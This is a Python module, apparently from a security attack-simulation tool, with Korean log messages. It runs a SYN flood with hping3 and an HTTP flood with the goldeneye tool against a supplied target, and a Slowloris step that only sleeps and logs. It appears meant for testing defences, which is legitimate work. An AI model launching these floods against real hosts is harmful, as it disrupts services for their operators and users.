import threading
import queue
import time
import re
import socket
from typing import Dict, Any, List
from urllib.parse import urlparse

from Simulator.utils.logging_manager import setup_logger
from Simulator.utils.subprocess_runner import SubprocessRunner

logger = setup_logger(name='DoS', file_logging=True)

class DoS:
    def __init__(self, target: str):
        self.target = target
        self.parsed_target = urlparse(self.target)
        self.host = self.parsed_target.hostname
        self.port = self.parsed_target.port or (443 if self.parsed_target.scheme == 'https' else 80)
        
        self.stop_event: threading.Event = None
        self.log_queue: queue.Queue = None
        self.pids: List[int] = []
        self.subprocess_runner: SubprocessRunner = None
        self.wsl_user = ""

    def _check_dependency(self, tool_names: List[str]) -> bool:
        dependency = True
        
        if not self.subprocess_runner:
            logger.error("SubprocessRunner가 초기화되지 않았습니다. run() 메서드가 먼저 호출되어야 합니다.")
            return False

        unique_tools = list(set(tool_names))
        
        for tool in unique_tools:
            if not self.subprocess_runner.check_tool_existence(tool):
                dependency = False
        
        return dependency

    def run(self, stop_event: threading.Event, log_queue: queue.Queue, pids: List[int], **args):
        self.stop_event = stop_event
        self.log_queue = log_queue
        self.pids = pids
        self.subprocess_runner = SubprocessRunner(logger, self.stop_event, self.log_queue, self.pids)
        
        result = {}
        types = args.get('types', [])
        
        if not self._check_dependency(types):
            return {"status": "error", "message": "필수 종속성이 충족되지 않았습니다."}
        
        if 'hping3' in types:
            result['hping3_result'] = self._hping3()
        if 'slowloris' in types:
            result['slowloris_result'] = self._slowloris()
        if 'goldeneye' in types:
            result['goldeneye_result'] = self._goldeneye()

        status = "success"
        failed_modules = []
        
        for module_name, res in result.items():
            if res and 'error' in res:
                status = 'failed'
                failed_modules.append(module_name)
            
        message = "모듈이 성공적으로 완료되었습니다." if status == "success" else f"다음 모듈에서 실패: {', '.join(failed_modules)}"
        logger.info(message, extra={'type': 'DoS'})

        return {"status": status, "message": message, "result": result}

    def _hping3(self):
        """
        Hping3를 사용한 SYN Flooding 공격을 시뮬레이션합니다.
        """
        if self.stop_event.is_set():
            return {"status": "stopped", "message": "사용자에 의해 중지되었습니다."}

        logger.info(f"Hping3 (SYN Flooding) 공격 시작: 대상 {self.host}:{self.port}", extra={'type': 'hping3'})
        
        hping3_cmd = [
            "sudo", "hping3", "-c", "100", "-i", "u1000", "-S", "-p", str(self.port), self.host
        ]
        
        success, stdout, stderr = self.subprocess_runner.execute_command(
            cmd=hping3_cmd, log_type="hping3"
        )
        
        if success:
            packets_sent = re.search(r'(\d+) packets transmitted', stdout)
            sent_count = packets_sent.group(1) if packets_sent else "Unknown"
            logger.info(f"Hping3 공격 완료: {sent_count}개의 SYN 패킷 전송", extra={'type': 'hping3'})
            return {"result": f"{sent_count}개의 SYN 패킷 전송됨"}
        else:
            return {"error": stderr}

    def _slowloris(self):
        """
        Slowloris 공격을 시뮬레이션합니다.
        """
        if self.stop_event.is_set():
            return {"status": "stopped", "message": "사용자에 의해 중지되었습니다."}

        logger.info(f"Slowloris 공격 시작: 대상 {self.target}", extra={'type': 'slowloris'})
        
        simulation_duration = 10
        start_time = time.time()
        
        while time.time() - start_time < simulation_duration and not self.stop_event.is_set():
            logger.debug(f"Slowloris 공격 진행 중... ({int(time.time() - start_time)}/{simulation_duration}초)", extra={'type': 'slowloris'})
            time.sleep(1)
        
        if self.stop_event.is_set():
            return {"status": "stopped", "message": "사용자에 의해 중지되었습니다."}
        else:
            logger.info("Slowloris 공격 완료: 서버 연결 풀 고갈 시뮬레이션 종료", extra={'type': 'slowloris'})
            return {"result": "Slowloris 공격 시뮬레이션 완료"}

    def _goldeneye(self):
        """
        GoldenEye 공격을 시뮬레이션합니다.
        """
        if self.stop_event.is_set():
            return {"status": "stopped", "message": "사용자에 의해 중지되었습니다."}
            
        logger.info(f"GoldenEye 공격 시작: 대상 {self.target}", extra={'type': 'goldeneye'})
        
        goldeneye_cmd = [
            "goldeneye", self.target
        ]
        
        success, stdout, stderr = self.subprocess_runner.execute_command(
            cmd=goldeneye_cmd, log_type="goldeneye"
        )
        
        if success:
            logger.info(f"GoldenEye 공격 완료: 서버에 대량의 POST 요청 전송", extra={'type': 'goldeneye'})
            return {"result": "GoldenEye 공격 완료"}
        else:
            return {"error": stderr}